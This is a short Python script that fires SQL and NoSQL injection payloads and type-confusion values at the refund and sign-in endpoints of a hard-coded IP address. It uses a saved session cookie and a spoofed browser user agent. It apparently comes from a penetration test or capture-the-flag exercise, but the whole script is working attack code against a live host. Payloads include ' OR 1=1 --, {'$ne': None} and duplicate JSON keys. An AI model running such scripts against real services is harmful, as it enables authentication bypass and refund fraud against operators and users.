import json, urllib.request, urllib.error, urllib.parse, time
B="http://20.207.193.56:8800"
UA="Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/152.0.0.0 Safari/537.36"
lsid=open('fuzz/lsid.txt').read().strip()
def req(path, data=None, headers=None, timeout=25, ctype='application/json'):
    h={"User-Agent":UA,"Cookie":"lsid="+lsid}
    if data is not None and ctype: h["Content-Type"]=ctype
    if headers: h.update(headers)
    r=urllib.request.Request(B+path, data=data, headers=h)
    time.sleep(0.45)
    try:
        with urllib.request.urlopen(r, timeout=timeout) as resp: return resp.status, resp.read().decode('utf8','replace')
    except urllib.error.HTTPError as e: return e.code, e.read().decode('utf8','replace')
    except Exception as e: return -1, str(e)
# refund orderId injection/type tests
tests = [
 ("sqli1", "' OR 1=1 --"),
 ("sqli2", "\" OR \"1\"=\"1"),
 ("sqli3", "1' OR '1'='1"),
 ("sqli4", "%' OR 1=1 --"),
 ("wild", "%"),
 ("ne", {"$ne": None}),
 ("obj", {"id": "x"}),
 ("arr", ["x"]),
 ("num", 1),
 ("bool", True),
 ("null", None),
 ("longhex", "0"*12),
]
for name, val in tests:
    st,b=req('/api/refund', json.dumps({"orderId": val}).encode())
    print("refund",name,st,b[:150].replace('\n',' '))
# signin injection/type tests
for name, body, ctype in [
  ("form-sqli", urllib.parse.urlencode({"email":"' OR 1=1 --","password":"x"}).encode(), 'application/x-www-form-urlencoded'),
  ("json-sqli", json.dumps({"email":"' OR 1=1 --","password":"x"}).encode(), 'application/json'),
  ("json-dup", b'{"email":"a@b.c","email":"x@y.z","password":"x"}', 'application/json'),
]:
    st,b=req('/signin', body, ctype=ctype)
    print("signin",name,st,b[:120].replace('\n',' '))
